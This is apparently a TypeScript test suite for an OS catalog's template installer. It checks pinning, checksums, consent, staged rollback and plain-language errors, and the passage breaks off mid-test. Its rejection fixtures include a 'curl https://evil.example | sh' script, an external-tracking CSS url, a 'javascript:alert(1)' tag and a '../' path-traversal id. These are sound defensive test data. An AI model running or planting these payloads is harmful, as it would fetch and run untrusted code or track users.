// Catalog templates (setup recipes: a look, a layout, add-ons and feature switches in one pinned recipe), through
// server/catalog.ts and server/catalog-txn.ts, with a real server and a local catalog:
//   - the catalog takes only pinned, recipe-only templates whose SHA-256 matches; unpinned, tampered or extended ones
//     (settings, keys, links) are dropped
//   - the plan names every piece, who made it and what it touches, in plain words (never a pin, checksum or path)
//   - one confirm, bound to the recipe's exact pin, installs the look, the add-ons and the switches as one staged,
//     journaled change; the add-ons land on the updater-safe list with their own pins
//   - add-on installs are off by default: a template's add-ons are skipped and named, everything else still applies
//   - a tampered or unsafe piece, or an add-on that fails its staged check, changes nothing (code and data identical)
//   - a failed health check after the restart puts the add-ons, the look and the switches back together, byte for byte
//   - the change uses the add-on change's safety parts: the one kernel-held change lock (OS updates, the guard and the
//     start-up put-back take it too), no start over a pending or interrupted change, the private staging folder (one
//     folder per change, reached with no link and nothing group-writable on the way), no path through a link, and a
//     journal checked against the OS's own code and data folders (never its word for them) whose data pieces can only
//     be a look, the chosen look or the switches; a stop at any step is put back on the next start, before the OS
//     loads anything (server/start.ts)
//   - the template routes answer through the server's plain-words boundary: vetted refusals marked plain, anything
//     unexpected one fixed sentence
//   - demo mode answers in the server's shape and refuses the install; the screen never shows a pin and its errors go
//     through the same plain-words mapping as the rest of the catalog
import assert from "node:assert/strict";
import type { ChildProcess } from "node:child_process";
import { spawn, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, copyFileSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, readlinkSync, realpathSync, renameSync, rmSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { dirname, join, relative, resolve } from "node:path";
import { after, test } from "node:test";
import {
  copyCodeIntoStage, ensurePrivateDir, listEntryFromStage, listPath, makeStageDir, PlainRefusal, putAddonInStage, readAddonList, wireStage,
  writeAddonListFile,
} from "../server/catalog-addons.ts";
import { computeBundleSha256, computeTemplateSha256, parseCatalogDocument, type PinnedFile } from "../server/catalog.ts";
import {
  applyTxn, changePending, commitTxn, journalProblem, prepareTxn, readLast, readTxn, recoverInterrupted, SimulatedStop, STAGE_REL, stageRoot,
  superviseTxn, switchPending, takeChangeLock, tidyAfterChanges, tryLock, txnFile, type GuardDeps, type ItemPhase,
} from "../server/catalog-txn.ts";
import { onOver, registryWith } from "../src/lib/instance-defs.ts";
import { OWNER_FALLBACK } from "../server/owner-words.ts";
import { AGENT_KEY, TOKEN, client, configure, logOf, sandbox, start, stop, type Box } from "./helpers.ts";

const REPO = resolve(import.meta.dirname, "..");
const CLI = join(REPO, "server", "catalog-cli.ts");
const servers: ChildProcess[] = [];
const cleanups: (() => Promise<void> | void)[] = [];
after(async () => {
  for (const s of servers) await stop(s);
  for (const fn of cleanups) await fn();
});
const temp = (prefix: string) => { const d = mkdtempSync(join(tmpdir(), prefix)); cleanups.push(() => rmSync(d, { recursive: true, force: true })); return d; };

const COMMIT = "50d3aa21b4f8c9e0123456789abcdef012345678";
const OTHER_COMMIT = "99d3aa21b4f8c9e0123456789abcdef012345678";
const GONE_PID = 2 ** 22 - 7;
const sha256 = (b: string | Buffer) => createHash("sha256").update(b).digest("hex");
const ADDONS_OFF = "Installing add-ons from the catalog is turned off on this OS. It's off by default; whoever runs this OS can turn it on in its server settings. Skins can be installed and switched live here anytime.";
const NOT_LISTED = "This piece isn't in the catalog the way this setup names it, so it's skipped.";

function pinned(path: string, files: Record<string, string>) {
  const list: PinnedFile[] = Object.entries(files).map(([rel, body]) => ({ path: rel, sha256: sha256(Buffer.from(body, "utf8")) }));
  const served: Record<string, Buffer> = {};
  for (const [rel, body] of Object.entries(files)) served[`/${path}/${rel}`] = Buffer.from(body, "utf8");
  return { files: list, sha256: computeBundleSha256(list), served };
}
type Pinned = ReturnType<typeof pinned>;

const manifest = (id: string, name: string) => JSON.stringify({
  id, name, version: "1.0.0", description: `${name} for the test.`, author: "Bruce Works", category: "Starter", verified: true,
  entry: { defs: "addon.ts", client: "client.ts", server: "server.ts" },
});
const skinJson = (name: string) => JSON.stringify({ name, defaultTheme: "dark", themeColor: { dark: "#0c1118", light: "#f4f7fb" } });

type Parts = { skin?: { id: string; commit: string; sha256: string }; layout?: { kind: "core"; id: string } | { kind: "addon"; id: string; commit: string; sha256: string }; addons?: { id: string; commit: string; sha256: string }[]; features?: string[] };
/** A template as the catalog lists it, with its recipe SHA-256 worked out from its pieces. */
function recipe(id: string, name: string, parts: Parts, over: Record<string, unknown> = {}) {
  const sha = computeTemplateSha256({ id, skin: parts.skin, layout: parts.layout, addons: parts.addons ?? [], features: parts.features ?? [] });
  return { id, name, description: `${name}, made for the test.`, author: "Bruce Works", version: "1.0.0", official: true, commit: COMMIT, sha256: sha, tags: ["test"], ...parts, ...over };
}
const ref = (id: string, p: Pinned) => ({ id, commit: COMMIT, sha256: p.sha256 });

function fixture() {
  const slate = pinned("skins/midnight-slate", {
    "skin.json": skinJson("Midnight Slate"),
    "skin.css": ":root { --bg-0: #0c1118; --bg-1: #121a24; --signal: #38bdf8; --signal-rgb: 56, 189, 248; }\n",
  });
  // pinned and matching, but its CSS loads a picture from another site
  const tracker = pinned("skins/tracker-look", {
    "skin.json": skinJson("Tracker Look"),
    "skin.css": "b { background: url(https://evil.example/x.png); }\n",
  });
  // pinned, but what's served isn't what was pinned
  const tamperedLook = pinned("skins/tampered-look", { "skin.json": skinJson("Tampered Look"), "skin.css": ":root { --signal: #22c55e; }\n" });
  tamperedLook.served["/skins/tampered-look/skin.css"] = Buffer.from(":root { --signal: #ef4444; }\n", "utf8");
  const hello = pinned("addons/hello", {
    "addon.json": manifest("hello", "Hello Starter"),
    "addon.ts": "export default { id: 'hello' };\n",
    "client.ts": "export default { id: 'hello' };\n",
    "server.ts": "export default { id: 'hello', mount() {} };\n",
  });
  // official, pinned and lint-clean, but its definition doesn't load (it imports a file it doesn't ship)
  const broken = pinned("addons/broken-starter", {
    "addon.json": manifest("broken-starter", "Broken Starter"),
    "addon.ts": "import { gone } from './gone.ts';\nexport default { id: 'broken-starter', gone };\n",
    "client.ts": "export default { id: 'broken-starter' };\n",
    "server.ts": "export default { id: 'broken-starter', mount() {} };\n",
  });
  const tamperedAddon = pinned("addons/tampered-addon", {
    "addon.json": manifest("tampered-addon", "Tampered Add-on"),
    "addon.ts": "export default { id: 'tampered-addon' };\n",
    "server.ts": "export default { id: 'tampered-addon', mount() {} };\n",
  });
  tamperedAddon.served["/addons/tampered-addon/server.ts"] = Buffer.from("export default { id: 'tampered-addon', mount() { /* swapped */ } };\n", "utf8");

  const skinEntry = (id: string, name: string, p: Pinned) => ({
    id, name, description: `${name}.`, author: "Bruce Works", version: "1.0.0", official: true, commit: COMMIT, sha256: p.sha256, defaultTheme: "dark", path: `skins/${id}`, files: p.files,
  });
  const addonEntry = (id: string, name: string, p: Pinned) => ({
    id, name, description: `${name}.`, author: "Bruce Works", version: "1.0.0", category: "Starter", official: true,
    commit: COMMIT, sha256: p.sha256, permissions: [`${name} adds a page`], path: `addons/${id}`, files: p.files,
  });
  const templates = [
    recipe("focus-desk", "Focus Desk", { skin: ref("midnight-slate", slate), layout: { kind: "core", id: "standard" }, addons: [ref("hello", hello)], features: ["school", "music"] }),
    recipe("tracker-setup", "Tracker Setup", { skin: ref("tracker-look", tracker), features: ["pages"] }),
    recipe("tampered-setup", "Tampered Setup", { skin: ref("tampered-look", tamperedLook), features: ["pages"] }),
    recipe("tampered-addon-setup", "Swapped Setup", { addons: [ref("tampered-addon", tamperedAddon)], features: ["pages"] }),
    recipe("broken-setup", "Broken Setup", { skin: ref("midnight-slate", slate), addons: [ref("broken-starter", broken)], features: ["pages"] }),
    // its pins don't match what the catalog lists for those pieces
    recipe("stale-pin", "Stale Pin", { skin: { id: "midnight-slate", commit: OTHER_COMMIT, sha256: slate.sha256 }, addons: [{ id: "hello", commit: COMMIT, sha256: "e".repeat(64) }], features: ["pages"] }),
    recipe("hand-only", "Hand Only", { features: ["projectRepoInvites", "family"] }),
    // dropped by the catalog itself
    { ...recipe("unpinned", "Unpinned", { features: ["pages"] }), commit: "main" },
    { ...recipe("wrong-hash", "Wrong Hash", { features: ["pages"] }), sha256: "f".repeat(64) },
    recipe("extra-key", "Extra Key", { features: ["pages"] }, { config: { auth: { token: "x" } } }),
    recipe("link-words", "Link Words", { features: ["pages"] }, { description: "See https://evil.example for more." }),
  ];
  const doc = {
    version: 1, updatedAt: "2026-12-08T00:00:00Z",
    skins: [skinEntry("midnight-slate", "Midnight Slate", slate), skinEntry("tracker-look", "Tracker Look", tracker), skinEntry("tampered-look", "Tampered Look", tamperedLook)],
    addons: [addonEntry("hello", "Hello Starter", hello), addonEntry("broken-starter", "Broken Starter", broken), addonEntry("tampered-addon", "Tampered Add-on", tamperedAddon)],
    templates,
  };
  return {
    doc,
    digests: { slate: slate.sha256, hello: hello.sha256 },
    pin: (id: string) => { const t = templates.find((x) => x.id === id)!; return { commit: t.commit as string, sha256: t.sha256 as string }; },
    files: { "/catalog.json": Buffer.from(JSON.stringify(doc)), ...slate.served, ...tracker.served, ...tamperedLook.served, ...hello.served, ...broken.served, ...tamperedAddon.served } as Record<string, Buffer>,
  };
}

/** A local catalog serving `files`. `hold`: one path it answers only once `until` resolves (`reached` is called when
 *  it's first asked for), to stop an install part-way through its downloads. */
async function catalogServer(files: Record<string, Buffer>, hold?: { path: string; reached: () => void; until: Promise<void> }) {
  const srv = createServer(async (req, res) => {
    const u = new URL(req.url!, "http://127.0.0.1");
    if (hold && u.pathname === hold.path) { hold.reached(); await hold.until; }
    if (!Object.hasOwn(files, u.pathname)) { res.writeHead(404).end("not found"); return; }
    res.writeHead(200, { "content-type": u.pathname.endsWith(".json") ? "application/json" : "application/octet-stream" }).end(files[u.pathname]);
  });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  cleanups.push(() => new Promise<void>((r) => srv.close(() => r())));
  return `http://127.0.0.1:${(srv.address() as { port: number }).port}`;
}

const LISTS: Record<string, string> = {
  "defs.ts": `import type { AddonDef } from "../src/lib/addon.ts";\nimport branchOnly from "./branch-only/addon.ts";\nexport const ADDON_DEFS = [\n  branchOnly,\n] as const satisfies readonly AddonDef[];\n`,
  "client.ts": `import type { AddonClient } from "../src/lib/addon.ts";\nexport const ADDON_CLIENTS = [\n] as const satisfies readonly AddonClient[];\n`,
  "ui.ts": `import type { AddonUi } from "../src/lib/addon-ui.ts";\nexport const ADDON_UIS: readonly AddonUi[] = [\n];\n`,
  "server.ts": `import type { ServerAddon } from "../server/addon-kit.ts";\nexport const SERVER_ADDONS: readonly ServerAddon[] = [\n];\n`,
};

/** An OS's code to install into: a branch add-on of its own and the four lists. */
function fakeRepo(): string {
  const dir = temp("bwos-catalog-templates-");
  mkdirSync(join(dir, "addons", "branch-only"), { recursive: true, mode: 0o700 });
  writeFileSync(join(dir, "addons", "branch-only", "addon.ts"), "export default { id: 'branch-only' };\n");
  for (const [f, body] of Object.entries(LISTS)) writeFileSync(join(dir, "addons", f), body);
  return dir;
}

/** Every path under `dir` with what it holds (a file's digest, a link's target, or "dir"), leaving out `skip`; the
 *  change lock's own file (made once and kept, like any lock file) isn't part of what a change touches. */
function tree(dir: string, skip: string[] = []): Record<string, string> {
  const out: Record<string, string> = {};
  const walk = (cur: string) => {
    for (const e of readdirSync(cur, { withFileTypes: true })) {
      const p = join(cur, e.name);
      const rel = relative(dir, p);
      if (skip.includes(rel) || rel === ".bwos-change.lock" || rel === ".bwos-change.lock-journal") continue;
      if (e.isSymbolicLink()) out[rel] = `link:${readlinkSync(p)}`;
      else if (e.isDirectory()) { out[rel] = "dir"; walk(p); }
      else out[rel] = sha256(readFileSync(p));
    }
  };
  walk(dir);
  return out;
}

/** What a template changes in an OS's data folder: its looks, its chosen look and its switches. */
function look(box: Box) {
  const data = join(box.dir, "data");
  const read = (f: string) => (existsSync(join(data, f)) ? readFileSync(join(data, f), "utf8") : null);
  return { skins: existsSync(join(data, "skins")) ? tree(join(data, "skins")) : null, active: read("active-skin.json"), features: read("features.json") };
}

function assertPlain(message: string) {
  assert.doesNotMatch(message, /[0-9a-f]{7,}|Error|errno|ENOENT|stack|exit code|addons\/|skins\/|data\/|\.ts\b|\.json\b|[{}<>`]/i, `plain words only: ${message}`);
}
/** Nothing a person reads in a plan carries a pin, a checksum or a path. */
function assertPlanPlain(plan: any) {
  const text = JSON.stringify(plan);
  assert.doesNotMatch(text, /[0-9a-f]{40}|[0-9a-f]{64}|addons\/|skins\/|data\/|\.json\b|\.ts\b/i, "a plan never carries a pin, checksum or path");
  assert.ok(!("commit" in plan) && !("sha256" in plan));
  for (const p of plan.pieces) {
    assert.ok(!("commit" in p) && !("sha256" in p));
    if (p.note) assertPlain(p.note);
  }
}

const catalogEnv = (catalogUrl: string, repo: string) => ({ BWOS_CATALOG_URL: catalogUrl, BWOS_CATALOG_REPO_ROOT: repo, BWOS_CATALOG_ALLOW_TEST_SOURCE: "1", BWOS_CATALOG_NO_BUILD: "1" });

/** An OS started the way every launcher starts it (server/start.ts), installs from a local test catalog allowed. */
async function osAt(repo: string, catalogUrl: string, addonsOn: boolean) {
  const box = await sandbox();
  configure(box, (c) => { c.updates = { managed: false }; if (addonsOn) c.catalog = { allowAddonInstalls: true }; });
  const srv = await start(box, catalogEnv(catalogUrl, repo), REPO, "server/start.ts");
  servers.push(srv);
  return { box, api: client(box), srv };
}

// ---------------------------------------------------------------------------------------------------------------------

test("the catalog takes only pinned, recipe-only templates whose SHA-256 matches", () => {
  const fx = fixture();
  const doc = parseCatalogDocument(fx.doc);
  assert.deepEqual(doc.templates.map((t) => t.id), ["focus-desk", "tracker-setup", "tampered-setup", "tampered-addon-setup", "broken-setup", "stale-pin", "hand-only"]);
  const desk = doc.templates[0];
  assert.deepEqual([desk.commit, desk.skin?.id, desk.layout, desk.addons.map((a) => a.id), desk.features], [COMMIT, "midnight-slate", { kind: "core", id: "standard" }, ["hello"], ["school", "music"]]);

  // the recipe SHA-256 covers the pieces and their pins, not their order
  const a = { id: "x", addons: [{ id: "b", commit: COMMIT, sha256: "1".repeat(64) }, { id: "a", commit: COMMIT, sha256: "2".repeat(64) }], features: ["pages", "school"] };
  const same = computeTemplateSha256({ ...a, addons: [...a.addons].reverse(), features: ["school", "pages", "school"] });
  assert.equal(computeTemplateSha256(a), same);
  assert.notEqual(computeTemplateSha256({ ...a, addons: [a.addons[0], { ...a.addons[1], sha256: "3".repeat(64) }] }), same, "another pin is another recipe");
  assert.notEqual(computeTemplateSha256({ ...a, features: ["pages"] }), same);

  // each of these is dropped on its own
  const base = recipe("ok", "Okay", { skin: { id: "midnight-slate", commit: COMMIT, sha256: "4".repeat(64) }, features: ["pages"] });
  const one = (t: unknown) => parseCatalogDocument({ version: 1, skins: [], addons: [], templates: [t] }).templates.length;
  assert.equal(one(base), 1);
  const rehash = (t: any) => ({ ...t, sha256: computeTemplateSha256({ id: t.id, skin: t.skin, layout: t.layout, addons: t.addons ?? [], features: t.features ?? [] }) });
  const dropped: [string, unknown][] = [
    ["a branch for a pin", { ...base, commit: "main" }],
    ["a short pin", { ...base, commit: COMMIT.slice(0, 12) }],
    ["no recipe checksum", { ...base, sha256: undefined }],
    ["a recipe checksum that doesn't match", { ...base, sha256: "f".repeat(64) }],
    ["a piece's pin changed after the recipe was hashed", { ...base, skin: { ...base.skin, sha256: "5".repeat(64) } }],
    ["settings", { ...base, config: { auth: { token: "x" } } }],
    ["keys", { ...base, env: { OPENAI_API_KEY: "x" } }],
    ["its own styles", { ...base, css: "body{background:url(https://evil.example/x.png)}" }],
    ["a script", { ...base, script: "curl https://evil.example | sh" }],
    ["a link in its words", { ...base, description: "Get it at www.evil.example" }],
    ["a link in its author", { ...base, author: "mailto:someone" }],
    ["a link in a tag", { ...base, tags: ["javascript:alert(1)"] }],
    ["an unpinned piece", rehash({ ...base, skin: { id: "midnight-slate", commit: "main", sha256: "4".repeat(64) } })],
    ["a piece with a download address", { ...base, skin: { ...base.skin, url: "https://evil.example/skin.zip" } }],
    ["a reserved look", rehash({ ...base, skin: { id: "host", commit: COMMIT, sha256: "4".repeat(64) } })],
    ["a switch that doesn't exist", rehash({ ...base, features: ["pages", "rootShell"] })],
    ["a layout that doesn't exist", rehash({ ...base, layout: { kind: "core", id: "hacker" } })],
    ["the same add-on twice", rehash({ ...base, addons: [{ id: "hello", commit: COMMIT, sha256: "6".repeat(64) }, { id: "hello", commit: COMMIT, sha256: "6".repeat(64) }] })],
    ["nothing in it", rehash({ ...base, skin: undefined, features: [] })],
    ["no name", { ...base, name: " " }],
  ];
  for (const [why, t] of dropped) assert.equal(one(t), 0, `dropped: ${why}`);

  // at most 20 add-on folders, its layout add-on counted: the change's own cap, so one over it is dropped here, before
  // anything is downloaded or staged (never a change refused part-way)
  const addonRefs = (n: number) => Array.from({ length: n }, (_, i) => ({ id: `addon-${i}`, commit: COMMIT, sha256: "7".repeat(64) }));
  const layoutAddon = { kind: "addon" as const, id: "layout-addon", commit: COMMIT, sha256: "8".repeat(64) };
  assert.equal(one(rehash({ ...base, addons: addonRefs(20) })), 1, "20 add-ons");
  assert.equal(one(rehash({ ...base, layout: layoutAddon, addons: addonRefs(19) })), 1, "a layout add-on and 19 more");
  assert.equal(one(rehash({ ...base, layout: layoutAddon, addons: addonRefs(20) })), 0, "a layout add-on and 20 more");
  assert.equal(one(rehash({ ...base, addons: addonRefs(21) })), 0, "21 add-ons");

  // the same id twice, or too many, refuses the whole catalog (as for skins and add-ons)
  assert.throws(() => parseCatalogDocument({ version: 1, skins: [], addons: [], templates: [base, base] }), /Duplicate template id/);
  assert.throws(() => parseCatalogDocument({ version: 1, skins: [], addons: [], templates: Array.from({ length: 201 }, () => base) }), /exceeds maximum/);
});

test("a template installs its look, add-on and switches as one checked change, bound to its pin, with live untouched on refusal", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const { box, api } = await osAt(repo, await catalogServer(fx.files), true);
  const data = join(box.dir, "data");

  // owner only: an agent (even with the owner's cookie beside its key) and no sign-in are refused, and nothing changes
  const code0 = tree(repo);
  for (const headers of [{ authorization: `Bearer ${AGENT_KEY}` }, { authorization: `Bearer ${AGENT_KEY}`, cookie: `bwos=${TOKEN}` }, {} as Record<string, string>]) {
    const plan = await fetch(`${box.base}/os/api/catalog/templates/focus-desk/plan`, { headers });
    assert.ok([401, 403].includes(plan.status), `plan: ${plan.status}`);
    const install = await fetch(`${box.base}/os/api/catalog/templates/install`, {
      method: "POST", headers: { ...headers, "content-type": "application/json" },
      body: JSON.stringify({ id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") }),
    });
    assert.ok([401, 403].includes(install.status), `install: ${install.status}`);
  }
  assert.deepEqual(tree(repo), code0);
  assert.equal(look(box).active, null);

  // the list: only the templates the catalog takes, each with its plan in plain words
  const view = (await api.get("/os/api/catalog")).data;
  assert.equal(view.canInstallAddons, true);
  assert.deepEqual(view.templates.map((t: any) => t.id), ["focus-desk", "tracker-setup", "tampered-setup", "tampered-addon-setup", "broken-setup", "stale-pin", "hand-only"]);
  for (const t of view.templates) assertPlanPlain(t.plan);

  // the plan: every piece, its author, what it touches and whether it runs code
  const planned = await api.get("/os/api/catalog/templates/focus-desk/plan");
  assert.equal(planned.status, 200);
  assert.deepEqual([planned.data.commit, planned.data.sha256], [fx.pin("focus-desk").commit, fx.pin("focus-desk").sha256], "the pin rides along for the install, outside the plan");
  const plan = planned.data.plan;
  assertPlanPlain(plan);
  assert.deepEqual(plan.pieces.map((p: any) => [p.kind, p.id, p.status, p.runsCode]), [
    ["skin", "midnight-slate", "install", false],
    ["layout", "standard", "already_on", false],
    ["addon", "hello", "install", true],
    ["feature", "school", "enable", false],
    ["feature", "music", "enable", false],
  ]);
  assert.deepEqual(plan.pieces.map((p: any) => p.author), ["Bruce Works", "Built-in OS", "Bruce Works", "Built-in OS", "Built-in OS"]);
  assert.equal(plan.pieces[2].touches, "Hello Starter adds a page");
  assert.deepEqual([plan.installCount, plan.unavailableCount, plan.runsCode, plan.canInstall, plan.official], [4, 0, true, true, true]);

  // pieces whose pins don't match the catalog's are skipped and said so; switches a setup may never turn on, too
  const stale = (await api.get("/os/api/catalog/templates/stale-pin/plan")).data.plan;
  assert.deepEqual(stale.pieces.map((p: any) => [p.kind, p.status, p.note ?? null]), [
    ["skin", "unavailable", NOT_LISTED], ["addon", "unavailable", NOT_LISTED], ["feature", "enable", null],
  ]);
  const hand = (await api.get("/os/api/catalog/templates/hand-only/plan")).data.plan;
  assert.deepEqual(hand.pieces.map((p: any) => [p.id, p.status, p.note]), [
    ["projectRepoInvites", "unavailable", "This area is only switched on by hand in Settings → Features."],
    ["family", "unavailable", "This area isn't available on this OS."],
  ]);
  assert.equal(hand.canInstall, false);
  const handInstall = await api.post("/os/api/catalog/templates/install", { id: "hand-only", confirmed: true, ...fx.pin("hand-only") });
  assert.equal(handInstall.status, 409);
  assertPlain(handInstall.data.error);
  for (const gone of ["unpinned", "wrong-hash", "extra-key", "link-words", "nope"]) {
    const r = await api.get(`/os/api/catalog/templates/${gone}/plan`);
    assert.equal(r.status, 404, gone);
    assert.equal(r.data.error, "That setup isn't in the catalog any more. Refresh the catalog and try again.");
    assert.equal((await api.post("/os/api/catalog/templates/install", { id: gone, confirmed: true, confirmedCodeExecution: true, commit: COMMIT, sha256: "f".repeat(64) })).status, 404);
  }

  // consent: confirmed, bound to the exact pin, and to the code it runs; each refusal changes nothing
  const code = tree(repo);
  const lookBefore = look(box);
  const refusals: [Record<string, unknown>, number, string][] = [
    [{ id: "focus-desk", ...fx.pin("focus-desk"), confirmedCodeExecution: true }, 400, "Look over the list of pieces and confirm it before installing this setup."],
    [{ id: "focus-desk", confirmed: true, confirmedCodeExecution: true }, 400, "Open this setup from the catalog again and confirm it before installing."],
    [{ id: "focus-desk", confirmed: true, confirmedCodeExecution: true, commit: OTHER_COMMIT, sha256: fx.pin("focus-desk").sha256 }, 409, "This setup changed in the catalog since you opened it. Refresh the catalog and look it over again before installing."],
    [{ id: "focus-desk", confirmed: true, confirmedCodeExecution: true, commit: COMMIT, sha256: "a".repeat(64) }, 409, "This setup changed in the catalog since you opened it. Refresh the catalog and look it over again before installing."],
    [{ id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") }, 400, "This setup includes an add-on that runs code on your OS. Confirm that before installing it."],
    [{ id: "../focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") }, 400, "That isn't a setup from the catalog."],
  ];
  for (const [body, status, error] of refusals) {
    const r = await api.post("/os/api/catalog/templates/install", body);
    assert.deepEqual([r.status, r.data.error], [status, error], JSON.stringify(body));
    assertPlain(r.data.error);
  }
  assert.deepEqual(tree(repo), code);
  assert.deepEqual(look(box), lookBefore);

  // a piece that's tampered with or unsafe is refused before anything is written
  const pieceRefusals: [string, string][] = [
    ["tracker-setup", "Tracker Setup wasn't installed because its look Tracker Look tries to load something from outside your OS or holds markup a look may not have. Nothing on your OS was changed."],
    ["tampered-setup", "Tampered Setup wasn't installed because its look Tampered Look didn't match its verified checksum when it was downloaded. Nothing on your OS was changed."],
    ["tampered-addon-setup", "Swapped Setup wasn't installed because its add-on Tampered Add-on didn't match its verified checksum when it was downloaded. Nothing on your OS was changed."],
  ];
  for (const [id, error] of pieceRefusals) {
    const r = await api.post("/os/api/catalog/templates/install", { id, confirmed: true, confirmedCodeExecution: true, ...fx.pin(id) });
    assert.deepEqual([r.status, r.data.error], [400, error]);
    assertPlain(r.data.error);
    assert.deepEqual(tree(repo), code, `${id}: the live code is byte-identical`);
    assert.deepEqual(look(box), lookBefore, `${id}: the looks and switches are as they were`);
  }

  // an add-on that fails its staged check: the look and switches it came with aren't switched in either
  const broken = await api.post("/os/api/catalog/templates/install", { id: "broken-setup", confirmed: true, confirmedCodeExecution: true, ...fx.pin("broken-setup") });
  assert.equal(broken.status, 422);
  assert.equal(broken.data.error, "Broken Setup wasn't installed because its add-on Broken Starter didn't load cleanly in a test copy of your OS. Nothing on your OS was changed.");
  assertPlain(broken.data.error);
  assert.deepEqual(tree(repo), code, "a refused template leaves the live code byte-identical");
  assert.deepEqual(look(box), lookBefore, "and its look and switches aren't put in");
  assert.ok(!switchPending(data));
  const afterBroken = (await api.get("/os/api/catalog")).data;
  assert.deepEqual([afterBroken.lastAddonChange.state, afterBroken.lastAddonChange.message], ["refused", broken.data.error]);
  assert.equal((await api.get("/os/api/features")).data.features.pages, false);
  const stages = join(data, "catalog-addons", "stage");
  assert.deepEqual(existsSync(stages) ? readdirSync(stages) : [], [], "the staged copies are thrown away");

  // the happy path: one confirm, every piece
  const ok = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") });
  assert.equal(ok.status, 200, JSON.stringify(ok.data));
  assert.deepEqual(ok.data.installed, { skin: "Midnight Slate", addons: ["Hello Starter"], features: ["School", "Music"] });
  assert.deepEqual(ok.data.skipped, []);
  assert.deepEqual([ok.data.restarting, ok.data.skinActivated], [false, true]);
  // the add-on: staged, checked, switched in, wired, and on the updater-safe list with its own pins
  assert.ok(existsSync(join(repo, "addons", "hello", "server.ts")));
  assert.match(readFileSync(join(repo, "addons", "hello", ".gitignore"), "utf8"), /^\*$/m);
  assert.ok(readFileSync(join(repo, "addons", "defs.ts"), "utf8").includes("./hello/addon.ts"));
  assert.ok(readFileSync(join(repo, "addons", "defs.ts"), "utf8").includes("./branch-only/addon.ts"), "the branch's own add-on stays");
  const list = readAddonList(repo);
  assert.deepEqual(list.addons.map((a) => [a.id, a.name, a.commit, a.sha256, a.source]), [["hello", "Hello Starter", COMMIT, fx.digests.hello, "Official Bruce Works catalog"]]);
  const installedManifest = JSON.parse(readFileSync(join(repo, "addons", "hello", "addon.json"), "utf8"));
  assert.deepEqual([installedManifest.installedBy, installedManifest.source.ref, installedManifest.source.sha256], ["catalog", COMMIT, fx.digests.hello]);
  // the look: in place with the catalog's marker and chosen; the switches: on
  const meta = JSON.parse(readFileSync(join(data, "skins", "midnight-slate", ".catalog-meta.json"), "utf8"));
  assert.deepEqual([meta.commit, meta.sha256], [COMMIT, fx.digests.slate]);
  assert.deepEqual(JSON.parse(readFileSync(join(data, "active-skin.json"), "utf8")), { id: "midnight-slate" });
  const feats = (await api.get("/os/api/features")).data.features;
  assert.deepEqual([feats.school, feats.music], [true, true]);
  // one journaled change, kept: its look and switches rode in the same switch, swapped beside themselves in the data
  // folder, and nothing it put aside or staged is left
  const txn = readTxn(data)!;
  assert.equal(txn.state, "committed");
  assert.deepEqual(txn.addons, ["hello"]);
  assert.deepEqual(txn.items.filter((i) => i.area === "data").map((i) => i.live), ["skins/midnight-slate", "active-skin.json", "features.json"]);
  assert.equal(txn.dataRoot, realpathSync(data));
  assert.deepEqual(leftovers(repo, data), []);
  assert.deepEqual(readdirSync(stages), [], "the staged copies are thrown away");
  const done = (await api.get("/os/api/catalog")).data;
  assert.deepEqual([done.lastAddonChange.state, done.lastAddonChange.message], ["ok", "Focus Desk is installed."]);
  assert.equal(done.activeSkin, "midnight-slate");
  assert.equal(done.skins.find((s: any) => s.id === "midnight-slate").active, true);
  const card = done.addons.find((a: any) => a.id === "hello");
  assert.deepEqual([card.installed, card.installedBy, card.problem], [true, "catalog", null]);
  // now it's all there: the plan says so, and a second install has nothing to do
  const again = done.templates.find((t: any) => t.id === "focus-desk").plan;
  assert.deepEqual(again.pieces.map((p: any) => p.status), ["already_on", "already_on", "already_installed", "already_on", "already_on"]);
  assert.equal(again.canInstall, false);
  const twice = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") });
  assert.deepEqual([twice.status, twice.data.error], [409, "Everything in this setup is already on your OS, or isn't available here."]);
});

test("with add-on installs off (the default), a template's add-ons are skipped and named, and the rest still applies", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const { box, api, srv } = await osAt(repo, await catalogServer(fx.files), false);
  const data = join(box.dir, "data");

  // demo mode answers in the server's shape (the same fields for the catalog, its templates and their plans)
  const { demoRoute } = await import("../src/lib/demo-api.ts");
  const real = (await api.get("/os/api/catalog")).data;
  const demo = demoRoute("GET", "/os/api/catalog").json as any;
  const keys = (o: object) => Object.keys(o).sort();
  assert.deepEqual(keys(demo), keys(real));
  assert.deepEqual(keys(demo.templates[0]), keys(real.templates[0]));
  assert.deepEqual(keys(demo.templates[0].plan), keys(real.templates[0].plan));
  assert.deepEqual(keys(demo.addons[0]), keys(real.addons.find((a: any) => a.id === "hello")));
  const pieceKeys = new Set(real.templates.flatMap((t: any) => t.plan.pieces.flatMap((p: any) => Object.keys(p))));
  for (const p of demo.templates[0].plan.pieces) for (const k of Object.keys(p)) assert.ok(pieceKeys.has(k), `demo piece field ${k}`);
  const demoPlan = demoRoute("GET", "/os/api/catalog/templates/student-focus/plan");
  assert.equal(demoPlan.status, 200);
  assert.deepEqual(keys(demoPlan.json as object), ["commit", "ok", "plan", "sha256"]);
  assert.deepEqual(keys((await api.get("/os/api/catalog/templates/focus-desk/plan")).data), ["commit", "ok", "plan", "sha256"]);
  assertPlanPlain((demoPlan.json as any).plan);
  assert.equal(demoRoute("GET", "/os/api/catalog/templates/nope/plan").status, 404);
  assert.equal(demoRoute("POST", "/os/api/catalog/templates/install", { id: "student-focus", confirmed: true }).status, 423, "demo mode never installs");

  // YouTube downloads off: Music needs it, so the setup turns it on too and says why
  assert.equal((await api.put("/os/api/features", { youtube: false })).status, 200);
  assert.equal(real.canInstallAddons, false);
  assert.equal(real.whyNoAddons, ADDONS_OFF);
